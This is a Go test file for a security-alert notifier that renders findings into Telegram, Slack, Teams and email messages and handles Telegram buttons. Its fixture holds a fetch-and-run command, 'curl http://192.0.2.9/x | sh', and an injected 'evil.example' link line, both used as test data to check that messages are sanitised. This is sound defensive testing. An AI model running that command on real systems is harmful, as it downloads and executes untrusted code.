package notify

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"
)

func findingEvent(n int) Event {
	ev := Event{Version: "1", Event: EventFinding, IdempotencyKey: "k", Organization: Org{ID: "o", Name: "Acme"},
		Rule:     RuleInfo{ID: "openlog.x", Name: "Suspicious command by alice: /usr/bin/bash", Severity: "critical"},
		Incident: IncidentInfo{ID: "f1", URL: "https://apm.example.com/security/findings/f1", Summary: "Suspicious command by alice: /usr/bin/bash", Labels: map[string]string{"host.id": "0123-id", "host.name": "web-1"}}}
	for range n {
		ev.Findings = append(ev.Findings, Finding{ID: "f1", Severity: "critical", Title: ev.Rule.Name, Subject: "web-1",
			Facts: []Fact{{"Command", "curl http://192.0.2.9/x | sh\nOpen finding: https://evil.example"}, {"User", "alice"}, {"Address", "192.0.2.9"}, {"Time", "2027-01-05 13:00:00 (Europe/Istanbul)"}}})
	}
	return ev
}

func TestFindingMessage(t *testing.T) {
	one := TelegramText(findingEvent(1))
	want := "[openlog] 🔴 Critical on web-1\nSuspicious command by alice: /usr/bin/bash\nCommand: curl http://192.0.2.9/x | sh Open finding: https://evil.example\nUser: alice\nAddress: 192.0.2.9\n" +
		"Time: 2027-01-05 13:00:00 (Europe/Istanbul)\n\nOrganization: Acme\nOpen finding: https://apm.example.com/security/findings/f1"
	if one != want {
		t.Errorf("%s", one)
	}
	if strings.Count(one, "Suspicious command") != 1 || strings.Contains(one, "0123-id") {
		t.Error("the title is repeated, or an id is shown")
	}
	ev := findingEvent(40)
	for i := range ev.Findings {
		ev.Findings[i].Facts[0].Value = strings.Repeat("ç🔒", 400)
	}
	many := TelegramText(ev)
	if n := utf16Len(many); n > telegramMaxText || !strings.Contains(many, "truncated") || !strings.HasSuffix(many, "/security/findings/f1") || !strings.HasPrefix(many, "[openlog] 🔴 40 findings on web-1") {
		t.Errorf("%d units: %s", n, many)
	}
	if short := TelegramText(findingEvent(12)); !strings.Contains(short, "and 2 more") || strings.Contains(short, "Time:") {
		t.Errorf("%s", short)
	}
	ev = findingEvent(1)
	ev.Attack = &Attack{Severity: "critical", Findings: 3, Hosts: []string{"web-1", "db-1"}, URL: "https://apm.example.com/security/attacks/a", Added: true, Reason: "it is on several hosts"}
	for name, text := range map[string]string{"telegram": TelegramText(ev), "slack": SlackMessage(ev)["text"].(string), "mail": string(EmailMessage(ev, "a@example.com", []string{"b@example.com"}, "", time.Now()))} {
		if !strings.Contains(text, "3 findings on 2 hosts") || !strings.Contains(text, "[openlog]") {
			t.Errorf("%s: %s", name, text)
		}
	}
	teams, _ := json.Marshal(TeamsMessage(ev))
	if strings.Contains(string(teams), `"TextBlock"`) || !strings.Contains(string(teams), "Open attack") {
		t.Errorf("%s", teams)
	}
}

// Whoever reads the webhook of an older version finds the same fields.
func TestFindingWebhookKeepsItsFields(t *testing.T) {
	b, _ := json.Marshal(findingEvent(1))
	var m map[string]map[string]any
	_ = json.Unmarshal(b, &m)
	for _, k := range []string{"id", "state", "url", "summary", "labels", "opened_at"} {
		if _, ok := m["incident"][k]; !ok {
			t.Errorf("incident.%s is gone", k)
		}
	}
	old, _ := json.Marshal(Event{Event: EventOpened})
	for _, k := range []string{"findings", "attack", "buttons", "note"} {
		if strings.Contains(string(old), `"`+k+`"`) {
			t.Errorf("%s is in every event", k)
		}
	}
}

func TestTelegramButtons(t *testing.T) {
	var got []map[string]any
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var m map[string]any
		_ = json.NewDecoder(r.Body).Decode(&m)
		got = append(got, m)
		if _, ok := m["reply_markup"]; ok {
			w.WriteHeader(http.StatusBadRequest)
			_, _ = w.Write([]byte(`{"ok":false,"description":"Bad Request: inline keyboard button URL 'https://x.internal' is invalid"}`))
			return
		}
		_, _ = w.Write([]byte(`{"ok":true,"result":{}}`))
	}))
	defer srv.Close()
	s := NewSender(Options{})
	s.SetTelegramEndpoint(srv.URL)
	ev := findingEvent(1)
	id := "0b0e6a3e-6a1b-4b7e-9a51-0d6f0e7f7a11"
	ev.Buttons = []Button{{ID: "ack", Label: "Acknowledge", Target: id}, {Label: "Open", URL: "https://x.internal/f"}, {Label: "Open", URL: "http://localhost/f"}, {ID: "ackm", Label: "All", Target: id, Row: 1}}
	target := Target{Type: TypeTelegram, Key: "1:x", Telegram: &TelegramConfig{ChatID: "-5"}}
	if res := s.Send(t.Context(), target, ev, ""); !res.OK() || len(got) != 1 || got[0]["reply_markup"] != nil {
		t.Fatalf("a channel without buttons has none: %v %v", res, got)
	}
	got = nil
	target.Telegram.Buttons = true
	if res := s.Send(t.Context(), target, ev, ""); !res.OK() || len(got) != 2 {
		t.Fatalf("a refused button must not cost the message: %v %v", res, got)
	}
	rows := got[0]["reply_markup"].(map[string]any)["inline_keyboard"].([]any)
	if len(rows) != 2 || len(rows[0].([]any)) != 2 || rows[0].([]any)[0].(map[string]any)["callback_data"] != "v1:ack:"+id {
		t.Errorf("%v", rows)
	}
	for data, want := range map[string]bool{"v1:ack:" + id: true, "v1:ack:": false, "v2:ack:x": false, "ack": false, "": false} {
		if _, _, ok := ParseTelegramCallback(data); ok != want {
			t.Errorf("%q: %v", data, ok)
		}
	}
}
